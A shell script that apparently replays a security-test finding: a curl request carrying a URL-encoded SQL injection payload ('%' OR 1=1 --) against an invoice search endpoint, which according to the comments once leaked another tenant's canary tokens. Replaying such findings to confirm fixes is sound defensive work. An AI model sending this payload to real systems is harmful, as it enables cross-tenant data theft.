#!/bin/sh
# Replay of Sparring Partner finding F1: SQL injection (CWE-89).
# Proof at the time: attacker (globex) received 3 canary tokens owned by acme.
# Usage: SP_TARGET=https://preview.example.com SP_TOKEN=<token of the caller> sh this-file
set -eu
curl -sS -X GET -H "Authorization: Bearer $SP_TOKEN" "$SP_TARGET"'/invoices/search?q=%25%27+OR+1%3D1+--'
# Before the fix the body contained canary tokens owned by another tenant.
